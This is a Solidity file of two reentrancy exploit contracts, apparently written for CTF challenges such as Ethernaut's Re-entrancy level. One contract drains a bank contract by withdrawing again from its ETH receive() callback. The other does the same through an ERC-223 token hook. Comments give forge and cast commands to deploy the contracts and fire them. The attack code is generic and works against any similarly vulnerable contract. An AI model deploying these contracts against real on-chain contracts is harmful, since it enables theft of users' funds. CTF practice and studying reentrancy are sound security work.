// SPDX-License-Identifier: MIT
// Reentrancy through an ETH transfer (Ethernaut Re-entrancy) and through an ERC-223 token hook (CTE Token bank).
// NOT compiled on the machine that wrote it (no solc there): run `forge build` once before a CTF.
pragma solidity ^0.8.20;

interface IBank {
    function deposit() external payable;          // rename: donate(address), deposit(), stake()...
    function withdraw(uint256 amount) external;
}

// forge create Reenter.sol:Reenter --constructor-args $TARGET --rpc-url $RPC --private-key $PK --broadcast
// cast send <addr> 'pwn()' --value 0.1ether --private-key $PK
contract Reenter {
    IBank public immutable target;
    address public immutable owner;
    uint256 public unit;

    constructor(address t) {
        target = IBank(t);
        owner = msg.sender;
    }

    function pwn() external payable {
        unit = msg.value;                               // deposited once, withdrawn many times
        target.deposit{value: unit}();
        target.withdraw(unit);
        (bool ok,) = owner.call{value: address(this).balance}("");
        require(ok, "payout failed");
    }

    receive() external payable {
        uint256 left = address(target).balance;
        if (left > 0) {                                 // stop condition, or the last call reverts everything
            target.withdraw(left < unit ? left : unit);
        }
    }
}

// Same idea when the callback is a token hook instead of an ETH transfer.
interface ITokenBank {
    function withdraw(uint256 amount) external;
    function balanceOf(address who) external view returns (uint256);
}

interface IToken223 {
    function transfer(address to, uint256 value) external returns (bool);
    function balanceOf(address who) external view returns (uint256);
}

contract ReenterTokenHook {
    ITokenBank public immutable bank;
    IToken223 public immutable token;
    uint256 public unit;

    constructor(address b, address t) {
        bank = ITokenBank(b);
        token = IToken223(t);
    }

    // 1. send your tokens to this contract   2. deposit(): forwards them to the bank   3. pwn()
    function deposit() external {
        unit = token.balanceOf(address(this));
        token.transfer(address(bank), unit);
    }

    function pwn() external {
        bank.withdraw(unit);
    }

    // ERC-223 hook; for ERC-777 implement tokensReceived(...) and register in the ERC-1820 registry
    function tokenFallback(address from, uint256, bytes calldata) external {
        if (from == address(bank) && token.balanceOf(address(bank)) >= unit) {
            bank.withdraw(unit);
        }
    }
}
